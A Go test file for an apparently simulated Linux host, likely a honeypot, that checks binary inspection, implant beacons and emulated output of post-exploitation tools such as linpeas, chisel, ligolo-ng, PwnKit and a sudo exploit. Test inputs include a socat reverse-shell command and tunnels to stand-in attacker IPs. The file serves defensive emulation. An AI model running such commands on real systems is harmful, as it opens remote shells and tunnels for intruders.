package shell

import (
	"bytes"
	"encoding/binary"
	"os"
	"regexp"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

// mkELF builds a minimal ELF64 little-endian program: machine, the loader it asks for ("" for a
// static one), the libraries it needs, and extra bytes (its strings).
func mkELF(machine uint16, interp string, needed []string, extra string) []byte {
	const phOff, phSize = 64, 56
	nph := 1
	if interp != "" {
		nph++
	}
	if len(needed) > 0 {
		nph++
	}
	data := phOff + phSize*nph
	var body bytes.Buffer
	interpAt := data + body.Len()
	body.WriteString(interp + "\x00")
	strAt := data + body.Len()
	strtab := []byte{0}
	var offs []int
	for _, n := range needed {
		offs = append(offs, len(strtab))
		strtab = append(strtab, n+"\x00"...)
	}
	body.Write(strtab)
	for body.Len()%8 != 0 {
		body.WriteByte(0)
	}
	dynAt := data + body.Len()
	dyn := func(tag, val uint64) {
		binary.Write(&body, binary.LittleEndian, tag)
		binary.Write(&body, binary.LittleEndian, val)
	}
	for _, o := range offs {
		dyn(1, uint64(o))
	}
	dyn(5, uint64(strAt))
	dyn(0, 0)
	dynLen := data + body.Len() - dynAt
	body.WriteString(extra)
	total := data + body.Len()

	b := make([]byte, data)
	copy(b, "\x7fELF\x02\x01\x01")
	le := binary.LittleEndian
	le.PutUint16(b[16:], 2)
	le.PutUint16(b[18:], machine)
	le.PutUint64(b[32:], phOff)
	le.PutUint16(b[54:], phSize)
	le.PutUint16(b[56:], uint16(nph))
	ph := func(i int, typ uint32, off, size int) {
		p := b[phOff+i*phSize:]
		le.PutUint32(p, typ)
		le.PutUint64(p[8:], uint64(off))
		le.PutUint64(p[16:], uint64(off))
		le.PutUint64(p[32:], uint64(size))
	}
	ph(0, 1, 0, total)
	i := 1
	if interp != "" {
		ph(i, 3, interpAt, len(interp)+1)
		i++
	}
	if len(needed) > 0 {
		ph(i, 2, dynAt, dynLen)
	}
	return append(b, body.Bytes()...)
}

func mkPE(machine uint16, dotnet bool) []byte {
	b := make([]byte, 0x200)
	copy(b, "MZ")
	binary.LittleEndian.PutUint32(b[0x3c:], 0x80)
	copy(b[0x80:], "PE\x00\x00")
	binary.LittleEndian.PutUint16(b[0x84:], machine)
	opt := 0x80 + 24
	binary.LittleEndian.PutUint16(b[opt:], 0x20b)
	if dotnet {
		binary.LittleEndian.PutUint32(b[opt+112+14*8:], 0x2008)
	}
	return b
}

func TestInspect(t *testing.T) {
	e := Inspect(mkELF(62, loader, []string{"libc.so.6", "libfoo.so.1"}, "\x00GET http://203.0.113.9:8443/beacon HTTP/1.1\x00198.51.100.7\x00c2.updates-cdn.net\x00127.0.0.1\x00"))
	if e == nil || e.Kind != "elf" || e.Arch != "x86-64" || e.Static || e.Interp != loader || strings.Join(e.Needed, ",") != "libc.so.6,libfoo.so.1" {
		t.Fatalf("%+v", e)
	}
	if strings.Join(e.URLs, ",") != "http://203.0.113.9:8443/beacon" || !strings.Contains(strings.Join(e.IPs, ","), "198.51.100.7") ||
		strings.Contains(strings.Join(e.IPs, ","), "127.0.0.1") || !strings.Contains(strings.Join(e.Hosts, ","), "c2.updates-cdn.net") {
		t.Fatalf("indicators: %+v", e)
	}
	if got := strings.Join(e.Endpoints(), ","); got != "203.0.113.9:8443,198.51.100.7:443" {
		t.Fatalf("endpoints %s", got)
	}
	if e := Inspect(mkELF(183, "/lib/ld-linux-aarch64.so.1", nil, "")); e.Arch != "aarch64" || e.Static {
		t.Fatalf("%+v", e)
	}
	if e := Inspect(mkELF(62, "", nil, "runtime.gopanic")); !e.Static || !e.Go {
		t.Fatalf("%+v", e)
	}
	if e := Inspect(mkPE(0x8664, true)); e.Kind != "pe" || e.Arch != "x86-64" || !e.DotNet {
		t.Fatalf("%+v", e)
	}
	if e := Inspect([]byte("#!/usr/bin/env python2\nprint 1\n")); e.Kind != "script" || e.Interp != "/usr/bin/env python2" {
		t.Fatalf("%+v", e)
	}
	if Inspect([]byte("hello")) != nil {
		t.Fatal("text is no program")
	}
}

func FuzzInspect(f *testing.F) {
	f.Add(mkELF(62, loader, []string{"libc.so.6"}, "http://1.2.3.4/x"))
	f.Add(mkPE(0x14c, false))
	f.Add([]byte("#!/bin/sh\n"))
	f.Fuzz(func(t *testing.T, b []byte) {
		if e := Inspect(b); e != nil {
			e.Endpoints()
			if len(e.IPs) > keepMax || len(e.URLs) > keepMax || len(e.Hosts) > keepMax || len(e.Needed) > neededOK {
				t.Fatalf("unbounded: %+v", e)
			}
		}
	})
}

// bash runs a line as a command over ssh does: bash -c, without ~/.bashrc's aliases.
func bash(h *Host, line string) ExecResult {
	return Exec(ExecRequest{Host: h, Line: line, Sess: &Session{Cwd: h.Cwd, Aliases: map[string]string{}}})
}

// drop puts a program the session wrote on the host, mode 0755.
func drop(h *Host, p string, data []byte) {
	h.Files[p] = string(data)
	h.Meta[p] = "0755 postgres postgres"
	h.change(p, Change{Data: string(data), Meta: h.Meta[p], Exe: Inspect(data)})
}

func TestDroppedProgramErrors(t *testing.T) {
	h := testHost(t)
	h.NoexecTmp = true
	home := "/var/lib/postgresql/"
	drop(h, "/tmp/x", mkELF(62, "", nil, ""))
	drop(h, "/dev/shm/x", mkELF(62, "", nil, ""))
	drop(h, home+"arm", mkELF(183, "/lib/ld-linux-aarch64.so.1", nil, ""))
	drop(h, home+"musl", mkELF(62, "/lib/ld-musl-x86_64.so.1", []string{"libc.musl-x86_64.so.1"}, ""))
	drop(h, home+"needfoo", mkELF(62, loader, []string{"libc.so.6", "libfoo.so.1"}, ""))
	drop(h, home+"py2", []byte("#!/usr/bin/python2\nprint 1\n"))
	drop(h, home+"envpy2", []byte("#!/usr/bin/env python2\nprint 1\n"))
	drop(h, home+"win.exe", mkPE(0x8664, false))
	for _, c := range []struct{ cmd, err string }{
		{"/tmp/x", "-bash: /tmp/x: Permission denied\n"},
		{"cd /dev/shm; ./x", "-bash: ./x: Permission denied\n"},
		{"/lib64/ld-linux-x86-64.so.2 /tmp/x", "/tmp/x: error while loading shared libraries: /tmp/x: failed to map segment from shared object\n"},
		{"/lib64/ld-linux-x86-64.so.2", "/lib64/ld-linux-x86-64.so.2: missing program name\nTry '/lib64/ld-linux-x86-64.so.2 --help' for more information.\n"},
		{"cd; ./arm", "-bash: ./arm: cannot execute binary file: Exec format error\n"},
		{"cd; ./musl", "-bash: ./musl: No such file or directory\n"},
		{"cd; ./needfoo", "./needfoo: error while loading shared libraries: libfoo.so.1: cannot open shared object file: No such file or directory\n"},
		{"cd; ./py2", "-bash: ./py2: /usr/bin/python2: bad interpreter: No such file or directory\n"},
		{"cd; bash -c ./py2", "bash: ./py2: /usr/bin/python2: bad interpreter: No such file or directory\n"},
		{"cd; bash -c ./arm", "bash: line 1: ./arm: cannot execute binary file: Exec format error\n"},
		{"cd; sh -c ./musl", "sh: 1: ./musl: not found\n"},
		{"cd; ./envpy2", "/usr/bin/env: ‘python2’: No such file or directory\n"},
		{"cd; ./win.exe", "-bash: ./win.exe: cannot execute binary file: Exec format error\n"},
		{"cd; sh -c ./arm", "sh: 1: ./arm: Exec format error\n"},
	} {
		if o := bash(h.Clone(), c.cmd); o.Stderr != c.err || o.Stdout != "" {
			t.Errorf("%s: %q %q", c.cmd, o.Stdout, o.Stderr)
		}
	}
	for cmd, want := range map[string]string{
		"mount | grep -E ' /(tmp|var/tmp|dev/shm) '": "tmpfs on /dev/shm type tmpfs (rw,nosuid,nodev,noexec,relatime,inode64)\n",
		"grep ' /tmp ' /proc/mounts":                 "tmpfs /tmp tmpfs rw,nosuid,nodev,noexec,relatime,size=2097152k,inode64 0 0\n",
		"df | grep /tmp":                             "2097152        4   2097148   1% /tmp\n", // /tmp/x takes a page
		"findmnt -n /var/tmp":                        "noexec",
	} {
		if o := Run(h.Clone(), cmd, ""); !strings.Contains(o.Stdout, want) {
			t.Errorf("%s: %q %q", cmd, o.Stdout, o.Stderr)
		}
	}
}

// An unprofiled program plays an implant behind the egress firewall: silent in the foreground
// until its connect gives up, in the process and socket tables when started in the background.
func TestImplantRuns(t *testing.T) {
	h := testHost(t)
	drop(h, "/var/lib/postgresql/upd", mkELF(62, "", nil, "\x00203.0.113.9:8443\x00https://203.0.113.9:8443/x\x00"))
	base := h.Clone()
	o := Run(h.Clone(), "cd; ./upd; echo $?", "")
	if o.Stdout != "1\n" || o.Stderr != "" || o.Sleep < 120 || len(o.Runs) != 1 || o.Runs[0].SHA256 == "" || o.Runs[0].Exe == nil ||
		!strings.Contains(strings.Join(o.Targets, ","), "203.0.113.9:8443") {
		t.Fatalf("foreground: %+v", o)
	}
	r := bash(h, "cd; nohup ./upd >/dev/null 2>&1 & sleep 1; ps aux | grep '[u]pd'; ss -tanp | grep SYN")
	if r.Sleep > 5 || !strings.Contains(r.Stdout, "./upd") || !strings.Contains(r.Stdout, "SYN-SENT 0      1") ||
		!strings.Contains(r.Stdout, "203.0.113.9:8443") || !regexp.MustCompile(`SYN-SENT 0      1         10\.20\.3\.15:\d+ +203\.0\.113\.9:8443 ?users:\(\("upd",pid=\d+,fd=3\)\)`).MatchString(r.Stdout) {
		t.Fatalf("background: %q %q sleep %v", r.Stdout, r.Stderr, r.Sleep)
	}
	pid := regexp.MustCompile(`(?m)^postgres +(\d+) `).FindStringSubmatch(r.Stdout)
	if pid == nil || len(r.Runs) != 1 || !r.Runs[0].Background {
		t.Fatalf("no pid: %q %+v", r.Stdout, r.Runs)
	}
	// A later request sees it running, can kill it, and then it is gone.
	h2 := base.Clone()
	h2.Apply(r.Files)
	if o := Run(h2.Clone(), "pgrep -a upd", ""); !strings.Contains(o.Stdout, pid[1]+" ") {
		t.Fatalf("pgrep: %q %q", o.Stdout, o.Stderr)
	}
	r2 := bash(h2, "kill "+pid[1]+"; pgrep upd; echo $?")
	if r2.Stdout != "1\n" || r2.Stderr != "" {
		t.Fatalf("kill: %q %q", r2.Stdout, r2.Stderr)
	}
	h3 := base.Clone()
	h3.Apply(r.Files)
	h3.Apply(r2.Files)
	if o := Run(h3, "ps aux | grep -c '[u]pd'", ""); o.Stdout != "0\n" {
		t.Fatalf("killed process is back: %q", o.Stdout)
	}
}

// linuxTools loads the Linux tool profiles from the plug-in.
func linuxTools(t *testing.T) []Tool {
	b, err := os.ReadFile("../../plugins/linux-tools/plugin.yaml")
	if err != nil {
		t.Fatal(err)
	}
	var pl struct {
		Tools []Tool `yaml:"tools"`
	}
	if err := yaml.Unmarshal(b, &pl); err != nil {
		t.Fatal(err)
	}
	for _, tl := range pl.Tools {
		if err := tl.Check(); err != nil {
			t.Fatal(tl.Name, err)
		}
	}
	return pl.Tools
}

func TestLinuxToolProfiles(t *testing.T) {
	h := testHost(t)
	h.Tools = linuxTools(t)
	home := "/var/lib/postgresql/"
	drop(h, home+"linpeas.sh", []byte("#!/bin/sh\nprintf ${BLUE}\"          $SCRIPTNAME-$VERSION ${YELLOW}by carlospolop\\n\"$NC;\n"))
	drop(h, home+"LinEnum.sh", []byte("#!/bin/bash\necho Local Linux Enumeration & Privilege Escalation Script\n"))
	drop(h, home+"pspy64", mkELF(62, "", nil, "github.com/dominicbreuker/pspy"))
	drop(h, home+"chisel", mkELF(62, "", nil, "github.com/jpillora/chisel"))
	drop(h, home+"agent", mkELF(62, "", nil, "github.com/nicocha30/ligolo-ng"))
	drop(h, home+"socat", mkELF(62, "", nil, "socat by Gerhard Rieger and contributors"))
	drop(h, home+"PwnKit", mkELF(62, "", nil, "GCONV_PATH=."))
	drop(h, home+"exploit-1", mkELF(62, loader, []string{"libc.so.6"}, "Backing up /etc/passwd to /tmp/passwd.bak"))
	drop(h, home+"sudo-hax-me-a-sandwich", mkELF(62, loader, []string{"libc.so.6"}, "CVE-2021-3156 PoC by blasty"))

	o := Run(h.Clone(), "cd; bash linpeas.sh", "")
	if !strings.Contains(o.Stdout, "LinPEAS-ng \x1b[1;33mby carlospolop") || !strings.Contains(o.Stdout, "\x1b[1;37mOS: \x1b[0mLinux version ") ||
		!strings.Contains(o.Stdout, "╣ \x1b[1;32mBasic information\x1b[1;34m ╠") || !strings.Contains(o.Stdout, "uid=112(postgres)") ||
		strings.Count(o.Stderr, ". ") != 45 || o.Sleep != 23 || o.Runs[0].Tool != "linpeas" {
		t.Fatalf("linpeas: %q %q %v", o.Stdout[max(0, len(o.Stdout)-600):], o.Stderr, o.Sleep)
	}
	if o2 := Run(h.Clone(), "cd; ./linpeas.sh", ""); o2.Stdout != o.Stdout {
		t.Error("linpeas run directly differs from bash linpeas.sh")
	}
	if o := Run(h.Clone(), "cd; ./LinEnum.sh", ""); !strings.Contains(o.Stdout, "# version 0.982") || !strings.Contains(o.Stdout, "[-] Current user/group info:\x1b[00m\nuid=112(postgres)") ||
		strings.Contains(o.Stdout, "shadow") {
		t.Errorf("linenum: %q", o.Stdout)
	}
	if o := Run(h.Clone(), "cd; ./pspy64", ""); !strings.Contains(o.Stdout, "██▓███") || !regexp.MustCompile(`CMD: UID=112   PID=812    \| /usr/lib/postgresql`).MatchString(o.Stdout) {
		t.Errorf("pspy: %q", o.Stdout)
	}
	if o := Run(h.Clone(), "cd; ./chisel client 203.0.113.9:8000 R:socks", ""); !regexp.MustCompile(`^\d{4}/\d\d/\d\d \d\d:\d\d:\d\d client: Connecting to ws://203.0.113.9:8000\n$`).MatchString(o.Stderr) {
		t.Errorf("chisel client: %q", o.Stderr)
	}
	r := bash(h.Clone(), "cd; ./chisel server -p 9001 --reverse & ss -tlnp | grep 9001")
	if !strings.Contains(r.Stderr, "server: Fingerprint ") || !strings.Contains(r.Stdout, "LISTEN 0      4096         0.0.0.0:9001") {
		t.Errorf("chisel server: %q %q", r.Stdout, r.Stderr)
	}
	hr := h.Clone()
	hr.Egress = "refused"
	if o := Run(hr, "cd; ./agent -connect 203.0.113.9:11601 -ignore-cert; echo $?", ""); o.Stdout != "1\n" ||
		!regexp.MustCompile(`^time="[^"]+Z" level=error msg="Connection error: dial tcp 203.0.113.9:11601: connect: connection refused"\ntime="[^"]+" level=fatal msg="Initial connection failed. Use -retry flag to enable automatic retry."\n$`).MatchString(o.Stderr) {
		t.Errorf("ligolo: %q %q", o.Stdout, o.Stderr)
	}
	if o := Run(hr.Clone(), "cd; ./socat TCP:203.0.113.9:4444 EXEC:/bin/bash", ""); !regexp.MustCompile(`^\d{4}/\d\d/\d\d \d\d:\d\d:\d\d socat\[\d+\] E connect\(5, AF=2 203.0.113.9:4444, 16\): Connection refused\n$`).MatchString(o.Stderr) {
		t.Errorf("socat: %q", o.Stderr)
	}
	if o := Run(h.Clone(), "cd; ./PwnKit; echo $?; ls -d GCONV*; cat .pkexec/gconv-modules", ""); o.Stdout != "127\nGCONV_PATH=.\nmodule UTF-8// PKEXEC// pkexec 2" {
		t.Errorf("pwnkit: %q %q", o.Stdout, o.Stderr)
	}
	if o := Run(h.Clone(), `cd; ./exploit-1; echo $?; [ "$(cat /etc/passwd)" = "$(cat /tmp/passwd.bak)" ] && echo same`, ""); o.Stdout != "1\nsame\n" || o.Stderr != "Password: su: Authentication failure\n" {
		t.Errorf("dirty pipe: %q %q", o.Stdout, o.Stderr)
	}
	if o := Run(h.Clone(), "cd; ./sudo-hax-me-a-sandwich 1", ""); o.Stdout != "" || !strings.HasPrefix(o.Stderr, "sudoedit: invalid option -- 's'\nusage: sudoedit -h | -V\n") || o.Exit != 1 {
		t.Errorf("samedit: %q %q", o.Stdout, o.Stderr)
	}
}
